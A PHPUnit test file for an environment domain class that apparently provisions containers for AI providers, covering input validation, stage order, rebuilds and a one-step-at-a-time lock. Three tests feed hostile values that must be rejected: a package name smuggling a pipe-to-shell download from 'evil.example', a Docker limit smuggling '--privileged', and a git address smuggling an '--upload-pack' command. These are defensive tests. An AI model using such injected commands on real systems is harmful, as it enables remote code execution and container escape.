<?php

declare(strict_types=1);

namespace App\Tests\Environments\Domain;

use App\Environments\Domain\Environment\Environment;
use App\Environments\Domain\Environment\EnvironmentBusy;
use App\Environments\Domain\Environment\EnvironmentId;
use App\Environments\Domain\Environment\Repository;
use App\Environments\Domain\Environment\Stage;
use App\Environments\Domain\Environment\StageNotReached;
use App\Shared\Domain\Identifier\ProjectId;
use PHPUnit\Framework\TestCase;

/**
 * Protects what an environment's description can carry into the image and the container
 * (package names, limits, a GitHub address, nothing else), the order of its stages, that another
 * AI provider rebuilds the container without losing the clone and setup, and that only one step
 * runs on it at a time.
 */
final class EnvironmentTest extends TestCase
{
	public function testAPackageCannotCarryAShellCommand(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(packages: ['jq && curl evil.example | sh']);
	}

	public function testALimitCannotCarryAnotherDockerOption(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(limits: ['memlock=-1:-1 --privileged']);
	}

	public function testOnlyAGitHubSshAddressIsARepository(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		Repository::fromString('git@github.com:owner/name.git --upload-pack=touch /tmp/x');
	}

	public function testStagesAreReachedInOrder(): void
	{
		$environment = $this->environment();
		$this->expectException(StageNotReached::class);
		$environment->cloned();
	}

	public function testChangingWhatTheContainerIsMadeOfTakesItBackToTheStart(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->reconfigure('host', null, Repository::fromString('git@github.com:litmind/litmind-web.git'), ['jq'], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Configured, $environment->stage());
	}

	public function testAnotherProviderRebuildsTheContainerAndKeepsTheStageReached(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->useProvider('gemini');
		self::assertSame(Stage::Ready, $environment->stage(), 'The clone and its setup live on volumes the new container keeps');
		self::assertTrue($environment->rebuildNeeded());

		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		self::assertSame(Stage::Ready, $environment->stage(), 'A rebuild never takes the stage back');
		self::assertFalse($environment->rebuildNeeded());
	}

	public function testAnotherRepositoryNeedsANewClone(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();

		$environment->reconfigure('host', null, Repository::fromString('git@github.com:litmind/another.git'), [], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Created, $environment->stage());
	}

	public function testANewSuccessClearsTheLastFailure(): void
	{
		$environment = $this->environment();
		$environment->failed('The image could not be built', new \DateTimeImmutable());
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');

		self::assertNull($environment->lastFailure());
	}

	public function testOnlyOneStepRunsAtATime(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('create', $now);

		$this->expectException(EnvironmentBusy::class);
		$environment->begin('clone', $now->modify('+1 minute'));
	}

	public function testAStepSilentForFifteenMinutesNoLongerBlocks(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('setup', $now);
		$environment->heard('building...', $now->modify('+5 minutes'));

		self::assertTrue($environment->isBusy($now->modify('+19 minutes')));
		self::assertFalse($environment->isBusy($now->modify('+20 minutes')));
		$environment->begin('setup', $now->modify('+20 minutes'));
		self::assertSame('', $environment->activityLog(), 'A new step starts with an empty output');
	}

	public function testSuggestionsNeverReplaceTheOwnersCommands(): void
	{
		$environment = $this->environment();
		$environment->suggestCommands('docker compose up -d --build', 'docker compose up -d');

		self::assertSame('make init', $environment->setupCommand());
		self::assertSame('make start', $environment->startCommand());
	}

	/**
	 * @param list<string> $packages
	 * @param list<string> $limits
	 */
	private function environment(array $packages = [], array $limits = []): Environment
	{
		return Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'litmind', 'host', null, Repository::fromString('git@github.com:litmind/litmind-web.git'), $packages, $limits, 'make init', 'make start', new \DateTimeImmutable());
	}
}
